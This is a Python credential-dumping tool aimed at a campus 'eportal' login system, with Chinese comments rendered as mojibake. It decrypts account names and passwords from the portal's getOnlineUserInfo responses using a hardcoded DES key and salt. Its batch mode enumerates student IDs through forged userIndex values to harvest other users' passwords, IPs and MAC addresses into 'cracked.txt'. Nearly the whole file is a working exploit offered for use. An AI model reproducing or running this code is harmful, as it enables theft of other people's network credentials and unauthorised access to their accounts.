#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
瀵嗙爜瑙ｅ瘑宸ュ叿 v3
鍙屽嚮鑷姩妯″紡锛氭鏌ュ缃?-> 璇锋眰鎺ュ彛 -> 瑙ｅ瘑瀵嗙爜 -> 鏄剧ず缁撴灉
"""

import sys
import re
import os
import urllib.parse
from hashlib import md5
from pyDes import des, CBC

# ======== 瑙ｅ瘑鏍稿績 ========

SALT = b'\xc7\x73\x21\x8c\x7e\xc8\xee\x99'
ITERATIONS = 20
PASSWORD_KEY = '12'

def get_derived_key():
    m = md5()
    m.update(PASSWORD_KEY.encode())
    m.update(SALT)
    result = m.digest()
    for i in range(1, ITERATIONS):
        m = md5()
        m.update(result)
        result = m.digest()
    return result[:8], result[8:]

def decrypt(text: str) -> str:
    """PBEWithMD5AndDES 瑙ｅ瘑"""
    key, iv = get_derived_key()
    encrypted = bytes.fromhex(text)
    encoder = des(key, CBC, iv)
    raw = encoder.decrypt(encrypted)
    padding = raw[-1]
    return raw[:-padding].decode('utf-8')

# ======== 宸ュ叿鍑芥暟 ========

def gbk_decode(text: str) -> str:
    """灏濊瘯 GBK 瑙ｇ爜涔辩爜涓枃"""
    if not text:
        return ""
    try:
        return text.encode('latin1').decode('gbk')
    except:
        return text

def print_banner():
    """鎵撳嵃绋嬪簭鏍囬"""
    print("瀵嗙爜瑙ｅ瘑宸ュ叿 ")
    #print(" getOnlineUserInfo 鎺ュ彛 -> 瑙ｆ瀽 selfUrl -> 瑙ｆ槑鏂嘰n")

def print_usage():
    """鎵撳嵃鐢ㄦ硶"""
    print("鐢ㄦ硶:")
    print("  decode.exe <name_enc> <pwd_enc>                          # 鐩存帴瑙ｅ姞瀵嗗瓧绗︿覆")
    print("  decode.exe <selfUrl>                                     # 瑙?selfUrl 涓殑鍙傛暟")
    print("  decode.exe <getOnlineUserInfo_url>                       # 鑷姩璇锋眰鎺ュ彛骞惰В瀵?)
    print("  decode.exe <getOnlineUserInfo_url> -u <userIndex>        # 甯︽寚瀹?userIndex 璇锋眰")
    print("  decode.exe batch <base_url> <start_id> <end_id>          # 鎵归噺鏋氫妇瀛﹀彿")
    print()
    print("  鐩存帴鍙屽嚮杩愯锛堟棤鍙傛暟锛? 鑷姩妫€娴嬪綋鍓嶆牎鍥綉鐧诲綍鐘舵€佸苟 dump 瀵嗙爜")

def pause_exit():
    """鏆傚仠绛夊緟鎸夐敭锛堥槻姝?cmd 鑷姩鍏抽棴锛?""
    print("\n鎸夊洖杞﹂敭閫€鍑?..")
    try:
        input()
    except:
        pass

# ======== 缃戠粶璇锋眰 ========

def http_get(url: str, timeout: int = 5) -> tuple:
    """GET 璇锋眰锛岃繑鍥?(鎴愬姛?, 鍝嶅簲鏂囨湰 鎴?閿欒淇℃伅)"""
    import urllib.request
    try:
        req = urllib.request.Request(url, headers={
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body = resp.read().decode('utf-8', errors='replace')
            return True, body
    except Exception as e:
        return False, str(e)


def check_network() -> bool:
    """妫€鏌ュ缃戞槸鍚﹁繛閫?""
    print("[*] 妫€鏌ョ綉缁滆繛閫氭€?..")
    for target in ["http://connect.rom.miui.com/generate_204",
                    "http://www.baidu.com",
                    "http://114.114.114.114"]:
        ok, msg = http_get(target, timeout=3)
        if ok:
            print("[+] 澶栫綉杩為€歕n")
            return True
    print("[-] 澶栫綉涓嶉€氾紙鍙兘鏈櫥褰曪級\n")
    return False


# ======== 鏍稿績閫昏緫 ========

def parse_selfurl(selfurl: str):
    """浠?selfUrl 鎻愬彇 name/password 骞惰В瀵?""
    qs = urllib.parse.parse_qs(urllib.parse.urlparse(selfurl).query)
    name_enc = qs.get('name', [''])[0]
    pwd_enc = qs.get('password', [''])[0]

    if not name_enc or not pwd_enc:
        print("[-] selfUrl 涓病鏈夋壘鍒?name 鎴?password 鍙傛暟")
        return None, None

    # 妫€鏌ユ槸鍚﹀寘鍚潪娉曞瓧绗︼紙濡傜渷鐣ュ彿 鈥︼級
    import re
    if not re.match(r'^[0-9a-fA-F]+$', name_enc):
        print("[-] name_enc 鍖呭惈闈炲崄鍏繘鍒跺瓧绗? %s" % repr(name_enc))
        name = None
    else:
        try:
            name = decrypt(name_enc)
        except Exception as e:
            print("[-] name 瑙ｅ瘑澶辫触: %s" % e)
            name = None

    if not re.match(r'^[0-9a-fA-F]+$', pwd_enc):
        print("[-] pwd_enc 鍖呭惈闈炲崄鍏繘鍒跺瓧绗? %s" % repr(pwd_enc))
        pwd = None
    else:
        try:
            pwd = decrypt(pwd_enc)
        except Exception as e:
            print("[-] password 瑙ｅ瘑澶辫触: %s" % e)
            pwd = None

    return name, pwd


def dump_user_info(data: dict) -> tuple:
    """鎵撳嵃鐢ㄦ埛淇℃伅骞惰В瀵嗗瘑鐮?""
    if not data:
        return None, None

    print("=" * 50)
    print("鐢ㄦ埛淇℃伅")

    key_fields = [
        ('result', '鐘舵€?),
        ('userName', '鐢ㄦ埛鍚?),
        ('userId', '瀛﹀彿'),
        ('userIp', 'IP 鍦板潃'),
        ('userMac', 'MAC 鍦板潃'),
        ('userGroup', '鐢ㄦ埛缁?),
        ('service', '鏈嶅姟'),
    ]

    service = data.get('service', '')

    for key, label in key_fields:
        val = data.get(key)
        if val and str(val).strip():
            display = gbk_decode(str(val))
            print("  %s: %s" % (label, display))

    if service:
        print("  鏈嶅姟鍚嶇О: %s" % gbk_decode(service))

    selfurl = data.get('selfUrl', '')
    if selfurl:
        print("\n[*] 姝ｅ湪瑙ｅ瘑...")
        name, pwd = parse_selfurl(selfurl)
        if name and pwd:
            # 鍏堝瓨鏂囦欢
            saved = False
            try:
                with open('cracked.txt', 'a', encoding='utf-8') as f:
                    ip = data.get('userIp', '')
                    mac = data.get('userMac', '')
                    f.write("%s\t%s\t%s\t%s\n" % (name, pwd, ip, mac))
                saved = True
            except:
                pass

            # 鍐嶆樉绀?            print()
            print("=" * 50)
            print("[OK] 瑙ｅ瘑鎴愬姛锛?)
            print("  璐﹀彿: %s" % name)
            print("  瀵嗙爜: %s" % pwd)
            print("=" * 50)
            if saved:
                print("[+] 宸蹭繚瀛樺埌 cracked.txt")

            return name, pwd
        else:
            print("[-] 瑙ｅ瘑澶辫触锛宻elfUrl 鍙傛暟鍙兘涓嶅畬鏁?)
    else:
        print("\n[-] 鍝嶅簲涓病鏈?selfUrl 瀛楁\n")

    return None, None


def auto_dump():
    """鑷姩妯″紡锛氭娴?-> 璇锋眰 -> 瑙ｅ瘑"""
    print()

    # 1. 妫€娴嬪缃?    online = check_network()

    # 2. 妫€娴?Portal 鎺ュ彛
    portal_url = "http://[PORTAL_SERVER]/eportal/InterFace.do?method=getOnlineUserInfo"
    print("[*] 妫€娴?Portal 鎺ュ彛: %s" % portal_url)
    ok, body = http_get(portal_url, timeout=5)

    if not ok:
        print("[-] Portal 鎺ュ彛涓嶅彲杈撅紝鍙兘涓嶅湪鏍″洯缃戠幆澧?)
        if not online:
            print("[-] 澶栫綉涓嶉€氾紝璇峰厛杩炴帴鏍″洯缃?)
        print()
        print_usage()
        pause_exit()
        return

    print("[+] Portal 鎺ュ彛鍙揪\n")

    # 3. 鐢ㄧ┖ userIndex 璇锋眰锛堝綋鍓嶅湪绾跨敤鎴凤級
    test_url = "%s&userIndex=" % portal_url
    print("[*] 璇锋眰 getOnlineUserInfo...")
    ok, body = http_get(test_url, timeout=5)

    if not ok:
        print("[-] 璇锋眰澶辫触: %s" % body)
        print("[-] 灏濊瘯鐩存帴璇锋眰鎺ュ彛...")
        ok, body = http_get(portal_url, timeout=5)

    if not ok:
        print("[-] 鎵€鏈夎姹傚潎澶辫触: %s" % body)
        pause_exit()
        return

    # 4. 瑙ｆ瀽 JSON
    import json
    try:
        data = json.loads(body)
    except json.JSONDecodeError:
        print("[-] JSON 瑙ｆ瀽澶辫触")
        if isinstance(body, str):
            print("鍘熷鍝嶅簲:\n%s" % body[:300])
        pause_exit()
        return

    # 5. 鏄剧ず骞惰В瀵?    dump_user_info(data)

    # 6. 鏆傚仠
    pause_exit()


# ======== userIndex 鏋勯€?========

KNOWN_MD5_PREFIX = "a3b6ed816d5bce0e2e3fa59d7fc84c7f"

def build_userindex(ip: str, student_id: str = ""):
    if student_id:
        return "%s_%s_%s" % (KNOWN_MD5_PREFIX, ip, student_id)
    return "%s_%s" % (KNOWN_MD5_PREFIX, ip)


# ======== 涓诲叆鍙?========

def main():
    # 澶勭悊 stdout 缂栫爜
    try:
        if sys.stdout.encoding and sys.stdout.encoding.upper() != 'UTF-8':
            sys.stdout.reconfigure(encoding='utf-8')
    except:
        pass

    # 鏃犲弬鏁?-> 鑷姩妯″紡
    if len(sys.argv) < 2 or (len(sys.argv) == 2 and sys.argv[1] in ['-h', '--help', '/?']):
        print_banner()
        if len(sys.argv) < 2:
            auto_dump()
        else:
            print_usage()
            pause_exit()
        return

    args = sys.argv[1:]

    # === 妯″紡: batch 鎵归噺鏋氫妇 ===
    if args[0] == 'batch' and len(args) >= 4:
        base_url = args[1]
        start_id = int(args[2])
        end_id = int(args[3])

        print("[*] 鎵归噺鏋氫妇妯″紡: %d -> %d" % (start_id, end_id))
        for sid in range(start_id, end_id + 1):
            student_id = str(sid)
            user_index = build_userindex("[USER_IP]", student_id)
            url = "%s&userIndex=%s" % (base_url, urllib.parse.quote(user_index))

            ok, body = http_get(url, timeout=5)
            if ok:
                import json
                try:
                    data = json.loads(body)
                    if data:
                        print("\n[+] 瀛﹀彿 %s 杩斿洖鏁版嵁" % student_id)
                        dump_user_info(data)
                except:
                    pass

            import time
            time.sleep(1.5)
        return

    # === 妯″紡: 鐩存帴浼犱袱涓姞瀵嗗瓧绗︿覆 ===
    if len(args) >= 2 and not args[0].startswith('http'):
        name_enc, pwd_enc = args[0], args[1]
        name = decrypt(name_enc)
        pwd = decrypt(pwd_enc)
        print("\n[OK] 瑙ｅ瘑缁撴灉:")
        print("  璐﹀彿: %s" % name)
        print("  瀵嗙爜: %s" % pwd)
        pause_exit()
        return

    # === 妯″紡: 浼?URL ===
    url = args[0]
    user_index = None

    if '-u' in args:
        idx = args.index('-u')
        if idx + 1 < len(args):
            user_index = args[idx + 1]

    if 'userIndex=' in url:
        parsed = urllib.parse.urlparse(url)
        qs = urllib.parse.parse_qs(parsed.query)
        user_index = qs.get('userIndex', [None])[0]

    if user_index:
        full_url = url
        if 'userIndex=' not in full_url:
            sep = '&' if '?' in url else '?'
            full_url = "%s%suserIndex=%s" % (url, sep, urllib.parse.quote(user_index))
    else:
        full_url = url

    if 'InterFace.do' in full_url or 'getOnlineUserInfo' in full_url:
        print("[*] 妫€娴嬪埌 getOnlineUserInfo 鎺ュ彛")
        ok, body = http_get(full_url, timeout=10)
        if ok:
            import json
            try:
                data = json.loads(body)
                dump_user_info(data)
            except json.JSONDecodeError:
                print("[-] JSON 瑙ｆ瀽澶辫触:\n%s" % body[:300])
        else:
            print("[-] 璇锋眰澶辫触: %s" % body)
        pause_exit()
    else:
        # 鐩存帴褰?selfUrl 瑙?        name, pwd = parse_selfurl(full_url)
        if name and pwd:
            print("\n[OK] 瑙ｅ瘑缁撴灉:")
            print("  璐﹀彿: %s" % name)
            print("  瀵嗙爜: %s" % pwd)
        pause_exit()


if __name__ == '__main__':
    main()
